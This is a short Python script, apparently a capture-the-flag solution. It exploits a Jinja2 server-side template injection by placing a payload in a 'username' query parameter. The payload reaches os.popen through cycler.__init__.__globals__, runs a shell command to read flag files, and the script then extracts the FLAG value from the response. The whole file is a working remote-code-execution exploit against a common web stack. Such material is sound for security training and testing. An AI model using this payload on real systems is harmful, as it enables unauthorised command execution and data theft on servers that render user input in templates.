import sys, re, urllib.request, urllib.parse
base = sys.argv[1].rstrip('/')
# username is concatenated into a Jinja2 template source: reach os through a default global and read flag.txt
p = "{{ cycler.__init__.__globals__.os.popen('cat flag.txt /flag.txt 2>/dev/null').read() }}"
body = urllib.request.urlopen(base + '/?username=' + urllib.parse.quote(p)).read().decode()
m = re.search(r'FLAG\{[^}]+\}', body)
if not m: print(body); sys.exit(1)
print(m.group(0))
